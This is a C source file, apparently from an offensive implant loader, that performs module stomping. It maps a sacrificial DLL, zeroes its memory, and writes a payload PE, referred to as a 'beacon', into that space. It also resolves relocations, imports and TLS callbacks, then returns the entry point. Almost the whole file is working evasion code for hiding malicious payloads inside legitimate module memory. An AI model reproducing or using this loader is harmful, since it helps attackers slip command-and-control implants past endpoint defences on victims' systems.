#include "Windows.h"
#include "lib/cstdlib.h"
#include "lib/hooks.h"
#include "lib/result.h"
#include "lib/structs.h"
#include "lib/winapi.h"
#include "lib/log.h"
#include "instance.h"
#include "../include/processor/peloading.h"
#include "config.h"

static void process_cleanup(PVOID base_address, Result r) {
    if (RESULT_FAILED(r) && base_address) {
        SIZE_T sz = 0;
        NtFreeVirtualMemory(xGetCurrentProcess(), &base_address, &sz, MEM_RELEASE);
    }
}

Result load_sacrifice_dll(OUT HMODULE *dllBase) {
    HANDLE hFile = CreateFileA(SACRIFICIAL_DLL, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return RESULT_WINAPI("CreateFileW");

    HANDLE hSection = NULL;
    NTSTATUS status = NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile);
    if (status != 0) return RESULT_NTAPI(status, "NtCreateSection");

    CloseHandle(hFile);

    PVOID mapped = NULL;
    SIZE_T viewSize = 0;
    status = NtMapViewOfSection(hSection, (HANDLE)-1, &mapped, 0, 0, NULL, &viewSize, ViewShare, 0, PAGE_READWRITE);
    NtClose(hSection);

    if (status != 0 || !mapped) return RESULT_NTAPI(status, "NtMapViewOfSection");

    *dllBase = mapped;
    return RESULT_OK;
}

Result check_dll_size(HMODULE hSacrificial, PIMAGE_NT_HEADERS pRealNt, PIMAGE_NT_HEADERS pSacNt) {
    SIZE_T sacrificialSize = (SIZE_T)pSacNt->OptionalHeader.SizeOfImage;
    SIZE_T beaconSize = (SIZE_T)pRealNt->OptionalHeader.SizeOfImage;

    if (beaconSize > sacrificialSize) {
        DERR("DLL too small: %d %d", beaconSize, sacrificialSize);
        return RESULT_APP("Sacrificial dll too small");
    }

    return RESULT_OK;
}

Result fix_memory_protections(HMODULE hSacrificial, PIMAGE_NT_HEADERS pSacNt) {
    SIZE_T page = 0x1000;
    ULONG oldProt = 0;
    NTSTATUS status = NtProtectVirtualMemory(xGetCurrentProcess(), (PVOID *)&hSacrificial, &page, PAGE_READWRITE, &oldProt);
    if (status != 0) return RESULT_NTAPI(status, "NtProtectVirtualMemory");

    PVOID mem = NULL;
    PIMAGE_SECTION_HEADER pSacSec = IMAGE_FIRST_SECTION(pSacNt);
    for (DWORD i = 0; i < pSacNt->FileHeader.NumberOfSections; i++) {
        if (!pSacSec[i].VirtualAddress) continue;
        SIZE_T secSize = pSacSec[i].SizeOfRawData ? pSacSec[i].SizeOfRawData : pSacSec[i].Misc.VirtualSize;
        if (!secSize) continue;

        mem = (PVOID)((ULONG_PTR)hSacrificial + pSacSec[i].VirtualAddress);
        status = NtProtectVirtualMemory(xGetCurrentProcess(), &mem, &secSize, PAGE_READWRITE, &oldProt);
        if (status != 0) return RESULT_NTAPI(status, "NtProtectVirtualMemory");
    }

    return RESULT_OK;
}

Result process_impl(PInstance inst, PBYTE binary, SIZE_T bin_len, PBYTE *entry_point, PVOID *mapped_address, SIZE_T *mapped_length) {
    Result r;
    PVOID base_address = NULL;
    PIMAGE_NT_HEADERS nt_headers = NULL;

    DINFO("Processing PE %x %x", binary[0], binary[1]);

    r = load_sacrifice_dll((HMODULE *)&base_address);
    if (RESULT_FAILED(r)) goto cleanup;

    DINFO("Loaded sacrifice DLL");

    PIMAGE_NT_HEADERS pSacNt = (PIMAGE_NT_HEADERS)((ULONG_PTR)base_address + ((PIMAGE_DOS_HEADER)base_address)->e_lfanew);

    nt_headers = (PIMAGE_NT_HEADERS)((ULONG_PTR)binary + ((PIMAGE_DOS_HEADER)binary)->e_lfanew);

    r = check_dll_size(base_address, nt_headers, pSacNt);
    if (RESULT_FAILED(r)) goto cleanup;

    DINFO("Sacrifice DLL size OK");

    r = fix_memory_protections(base_address, pSacNt);
    if (RESULT_FAILED(r)) goto cleanup;

    DINFO("Fixed memory protections");

    mem_set(base_address, 0, pSacNt->OptionalHeader.SizeOfImage);

    DINFO("Zeroed out dll");

    r = map_sections(binary, base_address, nt_headers);
    if (RESULT_FAILED(r)) goto cleanup;

    DINFO("Mapped sections");

    r = process_relocations(base_address, nt_headers);
    if (RESULT_FAILED(r)) goto cleanup;

    r = resolve_imports(base_address, nt_headers);
    if (RESULT_FAILED(r)) goto cleanup;

    r = set_section_permissions(base_address, nt_headers);
    if (RESULT_FAILED(r)) goto cleanup;

    r = process_tls_callbacks(base_address, nt_headers);
    if (RESULT_FAILED(r)) goto cleanup;

#ifdef MODULESTOMP_USE_EXPORT
    *entry_point = (PBYTE)xGetProcAddress((HMODULE)base_address, MODULESTOMP_EXPORT_NAME);
    if (*entry_point == NULL) {
        r = RESULT_APP("failed to resolve the configured PE export");
        goto cleanup;
    }
    DSUCC("PE loaded. Export %s: 0x%p", MODULESTOMP_EXPORT_NAME, *entry_point);
#else
    *entry_point = (PBYTE)base_address + nt_headers->OptionalHeader.AddressOfEntryPoint;
    DSUCC("PE loaded. Entry: 0x%p", *entry_point);
#endif
    if (nt_headers->FileHeader.NumberOfSections == 0 || IMAGE_FIRST_SECTION(nt_headers)[0].SizeOfRawData == 0) {
        r = RESULT_APP("payload has no mapped section");
        goto cleanup;
    }
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt_headers);
    *mapped_address = (PBYTE)base_address + section[0].VirtualAddress;
    *mapped_length = section[0].SizeOfRawData;
    r = RESULT_OK;

cleanup:
    process_cleanup(base_address, r);
    return r;
}
